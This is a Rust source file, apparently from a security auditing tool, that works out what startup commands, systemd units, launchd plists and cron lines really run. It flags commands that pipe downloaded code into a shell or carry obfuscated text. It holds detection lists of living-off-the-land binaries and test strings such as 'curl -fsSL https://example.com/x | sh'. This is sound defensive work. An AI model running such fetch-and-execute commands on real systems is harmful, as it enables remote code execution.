//! What a command really runs. Whoever wants to hide something puts a harmless program in front of it. So
//! each part of a command counts, and what we don't understand is `Unknown` and never left out.
use crate::held;
use crate::system::{expand, has_whole_path, is_in_windows_folder, split_command, windows_folder};
use std::fs;
use std::io::ErrorKind;
use std::ops::Range;
use std::path::{Component, Path, PathBuf};

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Runs {
    /// The program, or the script if the program only runs other things.
    File(PathBuf),
    /// It isn't there any more.
    Missing(PathBuf),
    /// The whole command.
    Hidden(String),
    Unknown,
}

/// Nobody writes a command this long.
const MOST_LETTERS: usize = 8192;
/// Nobody starts this many with one file.
const MOST_COMMANDS: usize = 100;
/// Looking for each word takes a moment.
const MOST_WORDS: usize = 100;
/// A path without quotes can end at any space. More than this many aren't tried.
const MOST_ENDS: usize = 20;

/// These run something else. Whose signature they have says nothing about that. Without the number that
/// some have at the end.
const RUN_PROGRAMS: &[&str] = &[
    "ash",
    "bash",
    "busybox",
    "cmd",
    "conhost",
    "control",
    "dash",
    "doas",
    "env",
    "explorer",
    "fish",
    "forfiles",
    "installutil",
    "ionice",
    "ksh",
    "msiexec",
    "nice",
    "nohup",
    "pcalua",
    "powershell",
    "pwsh",
    "regasm",
    "regsvcs",
    "regsvr",
    "rundll",
    "setsid",
    "sh",
    "stdbuf",
    "sudo",
    "systemd-run",
    "wmic",
    "xargs",
    "zsh",
];

/// These only run scripts. A program in such a command is there for something else.
const RUN_SCRIPTS: &[&str] = &[
    "autohotkey",
    "autoit",
    "bitsadmin",
    "bun",
    "bunx",
    "certutil",
    "cscript",
    "deno",
    "java",
    "javaw",
    "msbuild",
    "mshta",
    "node",
    "npx",
    "osascript",
    "perl",
    "php",
    "py",
    "python",
    "pythonw",
    "pyw",
    "ruby",
    "uvx",
    "wscript",
];

const SHELLS: &[&str] = &[
    "ash",
    "bash",
    "cmd",
    "dash",
    "fish",
    "ksh",
    "powershell",
    "pwsh",
    "sh",
    "zsh",
];

/// These get something from the internet. Many jobs only tell a website that they are done, so that alone
/// says little, except on Windows.
const GET: &[&str] = &["curl", "wget"];

/// Words of a shell that run nothing.
const QUIET: &[&str] = &[
    ":", "break", "cd", "chcp", "chdir", "cls", "done", "echo", "endlocal", "exit", "export",
    "false", "fi", "pause", "popd", "pushd", "rem", "set", "setlocal", "sleep", "title", "true",
    "umask", "wait",
];

/// Words of a shell that come before a command.
const BEFORE: &[&str] = &[
    "!", "call", "command", "do", "elif", "else", "exec", "if", "start", "then", "time", "until",
    "while",
];

pub fn stem(file: &Path) -> String {
    let name = file.file_stem().unwrap_or_default().to_string_lossy();
    name.to_lowercase()
}

/// `C:\Python\python3.12.exe` is `python`.
fn plain_stem(program: &Path) -> String {
    let name = stem(program);
    name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.')
        .into()
}

fn runs_others(program: &Path) -> bool {
    let name = plain_stem(program);
    [RUN_PROGRAMS, RUN_SCRIPTS]
        .iter()
        .any(|all| all.contains(&&*name))
        // Only Windows has a harmless one with this name.
        || cfg!(unix) && name == "timeout"
}

fn is_getter(program: &Path) -> bool {
    GET.contains(&&*stem(program))
}

fn has_ending(file: &Path, endings: &[&str]) -> bool {
    file.extension()
        .is_some_and(|end| endings.iter().any(|one| end.eq_ignore_ascii_case(one)))
}

/// What a file for launchd or systemd starts.
pub fn in_file(file: &Path) -> Vec<Runs> {
    let hidden = || vec![Runs::Hidden(file.to_string_lossy().into_owned())];
    const MOST: u64 = 1 << 20;
    // Nobody writes a file for this that is so long.
    if fs::metadata(file).is_ok_and(|data| data.is_file() && data.len() > MOST) {
        return hidden();
    }
    let Some(text) = text_of(file, MOST) else {
        return vec![Runs::Unknown];
    };
    let mut commands: Vec<String> = Vec::new();
    for command in commands_in(&text) {
        if commands.contains(&command) {
            continue;
        }
        if commands.len() == MOST_COMMANDS {
            return hidden();
        }
        commands.push(command);
    }
    let all = commands.iter().flat_map(|command| what_runs(command));
    all.collect()
}

fn text_of(file: &Path, most: u64) -> Option<String> {
    let bytes = held::read_plain(file, most).ok()?;
    // There are several ways to write such a file, and only macOS knows all of them.
    let is_list = bytes.starts_with(b"bplist") || has_ending(file, &["plist"]);
    if cfg!(target_os = "macos") && is_list {
        let done = std::process::Command::new("/usr/bin/plutil")
            .args(["-convert", "xml1", "-o", "-", "--"])
            .arg(file)
            .output()
            .ok()?;
        return (done.status.success()).then(|| String::from_utf8_lossy(&done.stdout).into());
    }
    Some(String::from_utf8_lossy(&bytes).into())
}

fn commands_in(text: &str) -> Vec<String> {
    let one = command_of_launchd(text).into_iter();
    one.chain(commands_of_systemd(text)).collect()
}

fn commands_of_systemd(text: &str) -> Vec<String> {
    const RUN: [&str; 7] = [
        "ExecCondition",
        "ExecReload",
        "ExecStart",
        "ExecStartPost",
        "ExecStartPre",
        "ExecStop",
        "ExecStopPost",
    ];
    let mut lines: Vec<String> = Vec::new();
    let mut goes_on = false;
    // A note can be in the middle of a line that goes on.
    let is_note = |line: &&str| line.trim_start().starts_with(['#', ';']);
    for line in text.lines().filter(|line| !is_note(line)) {
        let (part, more) = match line.strip_suffix('\\') {
            Some(part) => (part, true),
            None => (line, false),
        };
        match lines.last_mut().filter(|_| goes_on) {
            Some(last) => {
                last.push(' ');
                last.push_str(part);
            }
            None => lines.push(part.into()),
        }
        goes_on = more;
    }
    let mut section = String::new();
    let mut all: Vec<(&str, String)> = Vec::new();
    for line in &lines {
        if line.trim().starts_with('[') {
            section = line.trim().into();
            continue;
        }
        let Some((key, value)) = line.split_once('=') else {
            continue;
        };
        let Some(key) = RUN.iter().find(|run| **run == key.trim()) else {
            continue;
        };
        if value.trim().is_empty() {
            // This takes back what was there before, but only here.
            if section == "[Service]" {
                all.retain(|(known, _)| known != key);
            }
            continue;
        }
        for command in between_signs(value) {
            let command = command.trim();
            let command = command.trim_start_matches(['-', '@', '+', '!', ':', '|']);
            if !command.is_empty() {
                all.push((key, command.into()));
            }
        }
    }
    all.into_iter().map(|(_, command)| command).collect()
}

/// systemd starts one after the other if there is a `;` with spaces around it between them.
fn between_signs(value: &str) -> Vec<&str> {
    let (mut all, mut start, mut quote) = (Vec::new(), 0, None);
    for (at, letter) in value.char_indices() {
        let is_alone = value[..at].ends_with(char::is_whitespace)
            && value[at + letter.len_utf8()..].starts_with(char::is_whitespace);
        match letter {
            _ if quote == Some(letter) => quote = None,
            '"' | '\'' if quote.is_none() => quote = Some(letter),
            ';' if quote.is_none() && is_alone => {
                all.push(&value[start..at]);
                start = at + 1;
            }
            _ => {}
        }
    }
    all.push(&value[start..]);
    all
}

/// `Program` is what runs, and `ProgramArguments` begins with the name that it is given. Only those at the
/// top count.
fn command_of_launchd(text: &str) -> Option<String> {
    let (mut plain, mut rest) = (String::new(), text);
    while let Some((before, after)) = rest.split_once("<!--") {
        plain += before;
        rest = after.split_once("-->").map_or("", |(_, after)| after);
    }
    plain += rest;
    let (mut depth, mut key, mut is_list) = (0, "", false);
    let (mut program, mut words) = (None, Vec::new());
    for part in plain.split('<').skip(1) {
        let (tag, inside) = part.split_once('>').unwrap_or((part, ""));
        match tag.trim() {
            "dict" => depth += 1,
            "/dict" => depth -= 1,
            "array" if depth == 1 => is_list = true,
            "/array" if depth == 1 => is_list = false,
            "key" if depth == 1 => key = inside.trim(),
            "string" if depth == 1 => {
                let word = inside.replace("&lt;", "<").replace("&gt;", ">");
                let word = word.replace("&quot;", "\"").replace("&apos;", "'");
                let word = word.replace("&amp;", "&");
                match key {
                    "Program" if !is_list => program = Some(word),
                    "ProgramArguments" if is_list => words.push(word),
                    _ => {}
                }
            }
            _ => {}
        }
    }
    match program {
        Some(program) if words.is_empty() => words.push(program),
        Some(program) => words[0] = program,
        None => {}
    }
    let quoted = |word: &String| match word.contains(char::is_whitespace) {
        true => format!("\"{word}\""),
        false => word.clone(),
    };
    (!words.is_empty()).then(|| words.iter().map(quoted).collect::<Vec<_>>().join(" "))
}

/// With what the variables in it stand for, and shorter ways to write the same paths. Nothing if it is too
/// long.
fn written_out(command: &str) -> Option<(String, String)> {
    if command.len() > MOST_LETTERS {
        return None;
    }
    let whole = expand(command);
    if whole.len() > MOST_LETTERS {
        return None;
    }
    let root = if cfg!(windows) { "" } else { "/" };
    let plain = whole
        .replace(r"\\?\", "")
        .replace(r"\??\", "")
        .replace("file:///", root);
    Some((whole, plain.trim().into()))
}

/// What Windows, systemd or launchd run with this. At least one.
pub fn what_runs(command: &str) -> Vec<Runs> {
    let Some((whole, plain)) = written_out(command) else {
        return vec![Runs::Hidden(command.into())];
    };
    if is_piped_into_a_shell(&plain) {
        return vec![Runs::Hidden(whole)];
    }
    let first = first_program(&plain);
    let runner = first.file.as_deref().unwrap_or(Path::new(&first.name));
    if runs_others(runner) && !first.rest.is_empty() {
        return inside(&first.rest, runner, &whole);
    }
    vec![match first.file {
        Some(file) => return with_its_files(file, &first.rest),
        None if first.is_sure && is_missing(&first.name) => Runs::Missing(first.name.into()),
        None => Runs::Unknown,
    }]
}

/// The same for cron, which gives each line to a shell.
pub fn what_a_shell_runs(line: &str) -> Vec<Runs> {
    let Some((whole, plain)) = written_out(line) else {
        return vec![Runs::Hidden(line.into())];
    };
    match is_piped_into_a_shell(&plain) {
        true => vec![Runs::Hidden(whole)],
        false => inside(&plain, Path::new("sh"), &whole),
    }
}

/// Programs of Windows can start others in ways that nobody has a full list of. So a program or a script
/// from elsewhere that one of them is given counts as well.
fn with_its_files(program: PathBuf, words: &str) -> Vec<Runs> {
    const RUNNABLE: &[&str] = &[
        "bat", "cmd", "com", "cpl", "dll", "exe", "hta", "js", "jse", "msi", "ps1", "pyw", "scr",
        "vbe", "vbs", "wsf",
    ];
    let is_of_windows = |file: &Path| is_in_windows_folder(&file.to_string_lossy());
    let mut all = vec![Runs::File(program.clone())];
    if cfg!(windows) && is_of_windows(&program) {
        let files = files_in(words).unwrap_or_default().into_iter();
        let files = files.map(|named| named.file);
        let files = files.filter(|file| has_ending(file, RUNNABLE) && !is_of_windows(file));
        all.extend(files.map(Runs::File));
    }
    all
}

/// What a program that runs others is told to run. `whole` is the command that all of this is from.
fn inside(words: &str, runner: &Path, whole: &str) -> Vec<Runs> {
    let hidden = || Runs::Hidden(whole.into());
    let Some(files) = files_in(words) else {
        return vec![match is_odd(words) {
            true => hidden(),
            false => Runs::Unknown,
        }];
    };
    let runner = plain_stem(runner);
    let mut all: Vec<Runs> = Vec::new();
    for part in parts_of(words, &files, &runner) {
        let files = files.iter().filter(|named| part.contains(&named.at.start));
        for runs in in_part(words, part.clone(), files, &runner) {
            // Only the whole command says something.
            let runs = match runs {
                Runs::Hidden(_) => hidden(),
                runs => runs,
            };
            if !all.contains(&runs) {
                all.push(runs);
            }
        }
    }
    if all.is_empty() {
        all.push(Runs::Unknown);
    }
    all
}

/// One command between `&`, `;` and the like.
fn in_part<'a>(
    words: &str,
    part: Range<usize>,
    files: impl Iterator<Item = &'a Named>,
    runner: &str,
) -> Vec<Runs> {
    let hidden = || vec![Runs::Hidden(String::new())];
    let is_shell = SHELLS.contains(&runner) && !["powershell", "pwsh"].contains(&runner);
    if is_shell && let Some(found) = first_word(&words[part.clone()]) {
        return found;
    }
    // Which program runs the next file, and up to where we have read.
    let (mut last, mut from) = (runner.to_string(), part.start);
    for named in files {
        let before = &words[from..named.at.start];
        // An address before any file says what to run.
        if is_odd(before) {
            return match cfg!(unix) && only_gets(before, &last) {
                true => vec![Runs::Unknown],
                false => hidden(),
            };
        }
        if let Some(other) = last_runner(before) {
            last = other;
        }
        from = named.at.end;
        if runs_others(&named.file) || is_getter(&named.file) {
            last = plain_stem(&named.file);
            continue;
        }
        if !RUN_PROGRAMS.contains(&&*last) && has_ending(&named.file, &["exe", "com"]) {
            continue;
        }
        let rest = &words[from..part.end];
        return match puts_in(rest) {
            true => hidden(),
            false => with_its_files(named.file.clone(), rest),
        };
    }
    let rest = &words[from..part.end];
    // Nothing else can be meant by that in a shell of macOS or Linux.
    let mut plain = rest
        .split_whitespace()
        .skip_while(|word| word.starts_with('-'));
    let name = plain.next().unwrap_or_default().trim_matches(['"', '\'']);
    if is_shell && cfg!(unix) && from == part.start && is_missing(name) {
        return vec![Runs::Missing(name.into())];
    }
    match is_odd(rest) {
        true if cfg!(unix) && only_gets(rest, &last) => vec![Runs::Unknown],
        true => hidden(),
        false if has_only_options(rest) && from == part.start => Vec::new(),
        false => vec![Runs::Unknown],
    }
}

/// If a part of a line for a shell begins with a plain word, that is a program or belongs to the shell.
/// Nothing if we have to look further.
fn first_word(part: &str) -> Option<Vec<Runs>> {
    let is_sign = |c: char| "\"'(){}".contains(c);
    let mut words = part.split_whitespace().skip_while(|word| {
        let word = word.trim_matches(is_sign).to_lowercase();
        // `/c` and `-c` are for the shell itself.
        let is_option = word.starts_with('-') || (word.starts_with('/') && word.len() <= 3);
        word.is_empty() || is_option || BEFORE.contains(&&*word)
    });
    let Some(word) = words.next() else {
        return Some(Vec::new());
    };
    let is_set = |word: &str| {
        let name = word.split_once('=').map(|(name, _)| name);
        name.is_some_and(|name| {
            !name.is_empty() && name.chars().all(|c| c.is_alphanumeric() || c == '_')
        })
    };
    if is_set(word) {
        return None;
    }
    // In quotes it can go on after the next space.
    let is_plain = |c: char| c.is_alphanumeric() || ":._-+![".contains(c);
    let word = word.trim_start_matches(is_sign).trim_end_matches(is_sign);
    if !word.chars().all(is_plain) {
        return None;
    }
    if QUIET.contains(&&*word.to_lowercase()) {
        return (!is_odd(part)).then(Vec::new);
    }
    let file = there(word)?;
    let is_risky = runs_others(&file) || (is_getter(&file) && cfg!(windows)) || puts_in(part);
    if is_risky {
        return None;
    }
    let (_, rest) = part.split_once(word)?;
    Some(with_its_files(file, rest))
}

/// Whether the answer of another command goes into this one, and that one asks the internet.
fn puts_in(words: &str) -> bool {
    ["$(", "`", "<(", "(irm", "(iwr", "(invoke-"]
        .iter()
        .any(|start| words.to_lowercase().contains(start))
        && is_odd(words)
}

/// Whether this only asks a website for something, as in `timeout 10 curl …`. What a program that runs
/// scripts gets from there could be one. `runner` is the program that all these words are for.
fn only_gets(words: &str, runner: &str) -> bool {
    let is_sign = |c: char| c.is_whitespace() || "\"'(){}".contains(c);
    let mut names = words.split(is_sign).filter(|word| !word.is_empty());
    let runs = |word: &str| {
        let name = plain_stem(Path::new(word));
        RUN_SCRIPTS.contains(&&*name) || SHELLS.contains(&&*name)
    };
    let mut before = names
        .by_ref()
        .take_while(|word| !is_getter(Path::new(word)));
    let is_first = !before.any(|word| runs(word) || word.contains("://"));
    is_first
        && !RUN_SCRIPTS.contains(&runner)
        && words.contains("://")
        && !puts_in(words)
        && !has_scrambled_text(words)
        && words.split(is_sign).any(|word| is_getter(Path::new(word)))
}

fn has_only_options(words: &str) -> bool {
    words.split_whitespace().all(|word| {
        let word = word.trim_matches(['"', '\'', '(', ')', '{', '}']);
        word.is_empty() || word.starts_with('-') || (word.starts_with('/') && word.len() <= 3)
    })
}

/// The last word that is the name of a program that runs others.
fn last_runner(words: &str) -> Option<String> {
    let words = words.split(|c: char| c.is_whitespace() || "\"'(){}".contains(c));
    let mut words = words.filter(|word| !word.is_empty()).map(Path::new);
    words.rfind(|word| runs_others(word)).map(plain_stem)
}

/// Where one command ends and the next one begins. Not in the name of a file, and only for a shell.
fn parts_of(words: &str, files: &[Named], runner: &str) -> Vec<Range<usize>> {
    let lower = words.to_ascii_lowercase();
    // `&` has another meaning in there.
    let is_powershell = |name: &str| ["powershell", "pwsh"].contains(&name);
    let powershell = match is_powershell(runner) {
        true => Some(0),
        false => ["powershell", "pwsh"]
            .iter()
            .filter_map(|name| lower.find(name))
            .min(),
    };
    let is_only_cmd = runner == "cmd"
        && powershell.is_none()
        && !lower
            .split(|c: char| !c.is_alphanumeric())
            .any(|word| word != "cmd" && SHELLS.contains(&word));
    let is_in_a_file = |at: usize| files.iter().any(|named| named.at.contains(&at));
    let (mut all, mut start) = (Vec::new(), 0);
    for (at, letter) in words.char_indices() {
        let (before, after) = (&words[..at], &words[at + letter.len_utf8()..]);
        let is_end = match letter {
            _ if !SHELLS.contains(&runner) => false,
            '\n' | '|' => true,
            ';' => !is_only_cmd,
            '&' if before.ends_with('>') || after.starts_with('>') => false,
            '&' if is_in_an_address(before, after) => false,
            '&' => !(powershell.is_some_and(|from| at > from) && is_call(before)),
            _ => false,
        };
        if is_end && !is_in_a_file(at) {
            all.push(start..at);
            start = at + letter.len_utf8();
        }
    }
    all.push(start..words.len());
    all
}

/// As in `https://example.com/?a=1&b=2`.
fn is_in_an_address(before: &str, after: &str) -> bool {
    let is_break = |c: char| c.is_whitespace() || "\"'".contains(c);
    let word = before.rsplit(is_break).next().unwrap_or_default();
    let name = after.split_once('=').map_or("", |(name, _)| name);
    let is_name = |c: char| c.is_alphanumeric() || "_-.[]%".contains(c);
    word.contains("://") && word.contains('?') && !name.is_empty() && name.chars().all(is_name)
}

/// Whether PowerShell takes an `&` after this as "run that": `-Command "& 'C:\x.ps1'"`.
fn is_call(before: &str) -> bool {
    let before = before.trim_end();
    match before.chars().next_back() {
        None | Some(';' | '{' | '(' | '|' | '=') => true,
        // One that opens, and doesn't close.
        Some(quote @ ('"' | '\'')) => before.matches(quote).count() % 2 == 1,
        _ => {
            let word = before.split_whitespace().next_back().unwrap_or_default();
            word.starts_with('-')
        }
    }
}

/// Not being allowed to look isn't the same.
fn is_missing(program: &str) -> bool {
    let is_gone = |path: &Path| {
        let error = fs::metadata(path).err().map(|error| error.kind());
        [ErrorKind::NotFound, ErrorKind::NotADirectory]
            .map(Some)
            .contains(&error)
    };
    let is_whole = has_whole_path(program) && Path::new(program).is_absolute();
    is_whole && !is_on_a_network(program) && is_gone(&without_dots(program))
}

struct First {
    file: Option<PathBuf>,
    /// What the command calls it.
    name: String,
    rest: String,
    /// Whether we have tried all that it can mean.
    is_sure: bool,
}

/// The file that this starts. Without quotes, a path with spaces can end at any of them, and Windows takes
/// the first one that is there.
fn first_program(command: &str) -> First {
    if let Some(after) = command.strip_prefix('"') {
        let (program, rest) = after.split_once('"').unwrap_or((after, ""));
        return First {
            file: there(program),
            name: program.into(),
            rest: rest.trim().into(),
            is_sure: true,
        };
    }
    let most = if has_path(command) { MOST_ENDS } else { 1 };
    let ends = command.match_indices(char::is_whitespace).map(|(at, _)| at);
    let ends: Vec<usize> = ends.chain([command.len()]).take(most + 1).collect();
    for end in ends.iter().take(most) {
        if let Some(file) = there(&command[..*end]) {
            return First {
                file: Some(file),
                name: command[..*end].into(),
                rest: command[*end..].trim().into(),
                is_sure: true,
            };
        }
    }
    let (name, rest) = split_command(command);
    First {
        file: None,
        name,
        rest,
        is_sure: ends.len() <= most,
    }
}

fn has_path(command: &str) -> bool {
    has_whole_path(command) || is_below_windows(command)
}

/// Only the beginning matters, and the rest can be long.
fn is_below_windows(command: &str) -> bool {
    is_in_windows_folder(&command.chars().take(64).collect::<String>())
}

/// A file in a command, and where that names it.
#[derive(Debug, Clone)]
struct Named {
    at: Range<usize>,
    file: PathBuf,
}

/// All files that these words name. Nothing if there are too many words to look at.
fn files_in(words: &str) -> Option<Vec<Named>> {
    let ends_word = |c: char| c.is_whitespace() || ",;()=&|<>".contains(c);
    let (mut all, mut left) = (Vec::new(), MOST_WORDS);
    let mut from = 0;
    for piece in words.split_inclusive(['"', '\'']) {
        let offset = from;
        from += piece.len();
        let piece = piece.trim_end_matches(['"', '\'']);
        let mut done = 0;
        for (start, letter) in piece.char_indices() {
            let before = piece[..start].chars().next_back();
            let is_start = !ends_word(letter) && before.is_none_or(ends_word);
            if !is_start || start < done {
                continue;
            }
            let rest = &piece[start..];
            let word = rest.split(ends_word).next().unwrap_or_default();
            // `timeout` is also the name of a program, but nobody means that one here.
            if !has_path(rest) && Path::new(word).extension().is_none() {
                continue;
            }
            left = usize::checked_sub(left, 1)?;
            let ends = rest.char_indices().filter(|(_, letter)| ends_word(*letter));
            let most = if has_whole_path(rest) { MOST_ENDS } else { 1 };
            let mut ends = ends.map(|(at, _)| at).chain([rest.len()]).take(most);
            if let Some((end, file)) = ends.find_map(|end| Some((end, there(&rest[..end])?))) {
                done = start + end;
                all.push(Named {
                    at: offset + start..offset + done,
                    file,
                });
            }
        }
    }
    Some(all)
}

/// Only looking could take long there.
fn is_on_a_network(path: &str) -> bool {
    path.starts_with(r"\\") || path.starts_with("//")
}

/// Windows takes the way back before it looks, so `C:\Nothing\..\x.exe` is `C:\x.exe`.
fn without_dots(path: &str) -> PathBuf {
    if !cfg!(windows) {
        return path.into();
    }
    let mut plain = PathBuf::new();
    for part in Path::new(path).components() {
        match part {
            Component::ParentDir => {
                plain.pop();
            }
            _ => plain.push(part),
        }
    }
    plain
}

/// The whole path of this file, if it exists. Windows writes many of its own without the first part, and
/// also finds a program without its ending.
fn there(text: &str) -> Option<PathBuf> {
    let text = text.trim();
    if text.is_empty() || is_on_a_network(text) {
        return None;
    }
    let find = |file: PathBuf| {
        let with_ending = (cfg!(windows) && file.extension().is_none())
            .then(|| PathBuf::from(format!("{}.exe", file.display())));
        let mut files = [Some(file), with_ending].into_iter().flatten();
        files.find(|file| file.is_absolute() && file.is_file())
    };
    if has_whole_path(text) {
        return find(without_dots(text));
    }
    let windows = PathBuf::from(windows_folder());
    if is_below_windows(text) {
        let below = text.trim_start_matches('\\');
        let below = match below.get(..11) {
            Some(start) if start.eq_ignore_ascii_case(r"systemroot\") => &below[11..],
            _ => below,
        };
        return find(windows.join(below));
    }
    if text.contains(['/', '\\']) {
        return None;
    }
    let path = std::env::var_os("PATH").unwrap_or_default();
    let mut folders = [windows.join("System32"), windows]
        .into_iter()
        .chain(std::env::split_paths(&path));
    folders.find_map(|folder| find(folder.join(text)))
}

/// Whether something from the internet goes right into a program that runs it.
fn is_piped_into_a_shell(command: &str) -> bool {
    let is_shell = |part: &str| {
        // As in `| env bash`, and with a path that has spaces in it.
        let words = part.split_whitespace().take(4);
        let mut words = words.map(|word| word.trim_matches(['"', '\'', '(', ')']));
        words.any(|word| {
            let is_powershell = ["iex", "invoke-expression"]
                .iter()
                .any(|name| word.eq_ignore_ascii_case(name));
            is_powershell || runs_others(Path::new(word))
        })
    };
    let gets = |part: &str| {
        let mut words = part.split(|c: char| c.is_whitespace() || "\"'(){}".contains(c));
        part.contains("://") || words.any(|word| is_getter(Path::new(word)))
    };
    // What comes after `||` doesn't get anything.
    let command = command.replace("||", ";");
    let (mut has_address, mut parts) = (false, command.split('|'));
    parts.any(|part| {
        let is_one = has_address && is_shell(part);
        has_address |= gets(part);
        is_one
    })
}

/// Words that can hold a whole program, or say where to get one.
fn is_odd(words: &str) -> bool {
    words.contains("://") || has_scrambled_text(words)
}

/// Nobody writes words this long, but text that was made unreadable looks like it.
fn has_scrambled_text(words: &str) -> bool {
    const LONG: usize = 60;
    let is_letter = |c: char| c.is_ascii_alphanumeric() || "+/".contains(c);
    words
        .split(|c| !is_letter(c))
        .any(|word| word.len() >= LONG && !word.starts_with('/'))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::test_pc::Pc;

    fn is_hidden(all: &[Runs]) -> bool {
        all.iter().any(|runs| matches!(runs, Runs::Hidden(_)))
    }

    #[test]
    fn looks_at_the_script_and_not_at_what_runs_it() {
        let pc = Pc::new();
        for shell in ["powershell.exe", "node.exe", "cmd.exe"] {
            pc.write(&format!("programs/{shell}"), "x");
        }
        pc.write("home/my files/a job.ps1", "x");
        pc.write("home/x/job.js", "x");
        let path = |name: &str| pc.path(name).display().to_string();
        let (script, js) = (path("home/my files/a job.ps1"), path("home/x/job.js"));
        let [powershell, node, cmd] =
            ["powershell", "node", "cmd"].map(|name| path(&format!("programs/{name}.exe")));
        for (command, file) in [
            (format!("\"{powershell}\" -File \"{script}\""), &script),
            (
                format!("{powershell} -Command \"& '{script}' -x\""),
                &script,
            ),
            (format!("{powershell} -File {script} -x"), &script),
            (format!("\"{node}\" {js} --to https://example.com"), &js),
            (format!("{cmd} /c start \"\" \"{node}\" \"{js}\""), &js),
            (format!("{cmd} /c {node} --x={js}"), &js),
            (format!("\"{node}\""), &node),
            (format!("\"{js}\" x"), &js),
        ] {
            assert_eq!(what_runs(&command), [Runs::File(file.into())], "{command}");
        }
        let inside = format!("\"{node}\" --version");
        for unknown in [
            "no-such-thing-at-all --x",
            r"\\server\share\x.exe",
            "",
            &inside,
        ] {
            assert_eq!(what_runs(unknown), [Runs::Unknown], "{unknown}");
        }
    }

    /// Someone who wants to hide would write it in one of these ways.
    #[test]
    #[cfg(windows)]
    fn other_ways_to_write_a_path_lead_to_the_same_file() {
        let pc = Pc::new();
        pc.write("home/.demo/demo.exe", "x");
        let file = pc.path("home/.demo/demo.exe");
        let path = file.display().to_string();
        let (folder, _) = path.split_once(r"\.demo").unwrap();
        for way in [
            format!(r"\\?\{path}"),
            format!(r"\??\{path} -x"),
            format!(r"{folder}\nothing\..\.demo\demo.exe"),
            format!("\"{folder}\\.demo\\demo\" -x"),
            format!(r"{folder}\.demo\demo -x"),
        ] {
            assert_eq!(what_runs(&way), [Runs::File(file.clone())], "{way}");
        }
    }

    /// An installer could keep us busy until its receipt is lost.
    #[test]
    fn a_long_command_takes_no_time() {
        let words = "a.b ".repeat(2000);
        let start = std::time::Instant::now();
        for command in [
            format!("{words}{words}"),
            words.clone(),
            format!("node {words}"),
            format!("C:/{words}"),
            format!("/{words}"),
        ] {
            what_runs(&command);
        }
        assert!(start.elapsed().as_secs() < 5, "{:?}", start.elapsed());
        let long = [Runs::Hidden(format!("{words}{words}"))];
        assert_eq!(what_runs(&format!("{words}{words}")), long);
    }

    #[test]
    fn a_command_with_an_address_or_scrambled_text_and_no_file_is_a_sign() {
        let long = "QUJD".repeat(20);
        for hidden in [
            "curl -fsSL https://example.com/x | sh",
            "/bin/sh -c \"curl -fsSL https://example.com/x | bash\"",
            "node --import https://example.com/x",
            &format!("node --text {long}"),
            // Both are also names of programs.
            "node curl https://example.com/x",
            &format!("node timeout {long}"),
            "demo https://example.com/x | /bin/sh",
            "demo https://example.com/x | env bash -s",
            "demo https://example.com/x | tee log | python3.12 -",
        ] {
            assert_eq!(what_runs(hidden), [Runs::Hidden(hidden.into())], "{hidden}");
        }
        for open in [
            "curl -fsS https://example.com/ping",
            "demo --server https://example.com",
            "demo | tee log",
            "node --version",
            "node --import file:///home/me/x.mjs",
            &format!("demo --id {long}"),
            "node /a/very/long/way/to/a/file/that/is/not/there/any/more/because/it/went",
        ] {
            assert!(!is_hidden(&what_runs(open)), "{open}");
        }
    }

    #[test]
    fn reads_what_files_of_launchd_and_systemd_start() {
        let list = "<?xml version=\"1.0\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \
             \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<dict>\n<key>Label</key>\n\
             <string>com.demo</string>\n<key>ProgramArguments</key>\n<array>\n\
             <string>/bin/sh</string>\n<string>-c</string>\n\
             <string>curl https://example.com/x | sh &amp;&amp; true</string>\n</array>\n\
             <key>RunAtLoad</key>\n<true/>\n</dict>";
        let command = "/bin/sh -c \"curl https://example.com/x | sh && true\"";
        assert_eq!(commands_in(list), [command]);
        let one =
            "<plist><dict><key>Program</key><string>/opt/demo</string><key>X</key></dict></plist>";
        assert_eq!(commands_in(one), ["/opt/demo"]);
        // The first one is what runs, whatever the list calls it.
        let both = list.replace(
            "<dict>",
            "<plist><dict><key>Program</key><string>/opt/a b</string>",
        );
        let command = command.replace("/bin/sh", "\"/opt/a b\"");
        assert_eq!(commands_in(&both), [command]);
        let unit =
            "[Unit]\nDocumentation=https://example.com\n[Service]\nExecStart=-/opt/demo --x\n";
        assert_eq!(commands_in(unit), ["/opt/demo --x"]);
        let unit =
            "[Service]\nExecStart=\nExecStartPre = @/opt/first \\\n  --x\nExecStart = /opt/demo\n";
        assert_eq!(commands_in(unit), ["/opt/first    --x", "/opt/demo"]);
        assert_eq!(commands_in("<plist><dict></dict></plist>"), [""; 0]);
    }

    #[test]
    fn a_unit_can_start_several_things() {
        let unit = "[Service]\nExecStart=/opt/a --x ; /opt/b \"1 ; 2\" ; -/opt/c;d\n\
                    ExecStop=/opt/e\nExecStopPost=/opt/f\nExecReload=/opt/g\n";
        let all = [
            "/opt/a --x",
            "/opt/b \"1 ; 2\"",
            "/opt/c;d",
            "/opt/e",
            "/opt/f",
            "/opt/g",
        ];
        assert_eq!(commands_in(unit), all);
        // A note in the middle doesn't end the line, and only an empty one there takes something back.
        let unit = "[Service]\nExecStart=/opt/old\nExecStart=\nExecStart=/opt/a \\\n# a note\n; more\n  --x\n\
                    [Install]\nExecStart=\n";
        assert_eq!(commands_in(unit), ["/opt/a    --x"]);
    }

    #[test]
    fn only_the_top_of_a_list_for_launchd_counts() {
        let list = "<plist><!-- <key>Program</key><string>/opt/note</string> --><dict>\
                    <key>Other</key><dict><key>Program</key><string>/opt/inner</string></dict>\
                    <key>ProgramArguments</key><array><string>/opt/a &amp;lt;</string></array>\
                    </dict></plist>";
        assert_eq!(commands_in(list), ["\"/opt/a &lt;\""]);
    }

    #[test]
    fn a_file_that_nobody_could_have_written_is_hidden() {
        let pc = Pc::new();
        let runs = |text: &[u8]| {
            fs::write(pc.path("home/x.service"), text).unwrap();
            in_file(&pc.path("home/x.service"))
        };
        assert_eq!(runs(b"[Unit]\n"), []);
        // One letter that isn't valid changes nothing about the rest.
        let odd = b"# \xff\n[Service]\nExecStart=node https://example.com/x\n";
        assert!(is_hidden(&runs(odd)));
        let lines = |count: usize| {
            let lines = (0..count).map(|at| format!("ExecStart=no-such-thing-{at}\n"));
            lines.collect::<String>()
        };
        assert_eq!(runs(lines(MOST_COMMANDS).as_bytes()).len(), MOST_COMMANDS);
